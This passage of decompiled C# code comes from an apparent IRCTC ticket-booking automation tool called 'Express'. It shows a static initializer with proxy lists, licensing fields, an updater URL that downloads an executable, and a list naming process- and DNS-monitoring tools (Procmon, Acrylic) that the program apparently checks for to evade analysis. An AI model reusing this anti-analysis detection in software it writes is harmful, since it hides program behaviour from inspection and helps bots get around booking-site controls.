		string item28 = "ACRYLIC";
		list28.Add(item28);
		List<string> list29 = list_1;
		string item29 = "PROCMON";
		list29.Add(item29);
		List<string>
            list30 = list_1;
            string item30 = "PROCESS MONITOR";
            list30.Add(item30);
            }

            static Program()
            {
        try { Directory.SetCurrentDirectory(Application.StartupPath); } catch { }
        string text = "000";
            rp = text;
            string updateURI = "https://expressts.co.in/api/files/Updater.exe";
            UpdateURI = updateURI;
            list_0 = new List<string>();
		dictionary_0 = new Dictionary<string, string>();
		dictionary_00 = new Dictionary<string, string>();
		dictionary_1 = new Dictionary<int, string>();
		dictionary_01 = new Dictionary<string, string>();
		dictionary_2 = new Dictionary<string, string>();
		dictionary_3 = new Dictionary<string, string>();
		list_SelectedIRCTCid = new Dictionary<string, string>();
		dictionary_4 = new Dictionary<string, string>
            ();
            clientID = "";
            string_00 = "";
            mac = "";
            string_1A = "";
            DBPASS = "";
            IsDemo = false;
            string_01 = "";
            Credit = 0;
            int_0 = 0;
            int_1 = 0;
            bool_0 = false;
            mySettings_0 = null;
            class28_0 = null;
            string text2 = "0";
            string_3 = text2;
            int_2 = 0;
            dateTime_0 = DateTime.Now.AddDays(-1.0);
            int_Slot = 1;
            slot = 1;
            int_5 = 10;
            string_4 = "";
            list_1 = new List<string>();
		list_Proxy = new List<string>();
		list_3 = new List<string>();
		bool_1 = false;
		frmMain_0 = null;
		bool_3 = false;
		int_4 = 1050;
		string_bhim_exist = "";
		string_pdf_exist = "";
		string_ocr_exist = "";
		string_Weblogger_exist = "";
		string_5 = "";
		string_6 = "";
		string_7 = "";
		string_8 = "";
		ExpiryDay = 0;
		string_9 = "";
		string_10 = "";
		string text3 = "http";
		string_11 = text3;
		bool_5 = false;
		string_updat_exist = "";
		string_13 = "";
		string_14 = "";
		PaidStatus = "";
		LicStatus = "";
		string_15 = "";
		process_0 = null;
		bool_6 = false;
		bool_7 = true;
		bool_VSC = false;
		token_ = false;
		ExeName = AppDomain.CurrentDomain.FriendlyName;
		string appName = "Express";
		AppName = appName;
		bool_8 = false;
		bool_UpdtAvl = false;
		bool_IsFileUpdtAvl = false;
		bool_IsExeUpdtAvl = false;
        string fontLink = "https://expressts.co.in/api/fonts/DS-Digital.ttf";
        FontLink = fontLink;
		BookingAllowEdge = false;
		BookingAllowChrome = false;
		BookingAllowChromeBeta = false;
	}
}
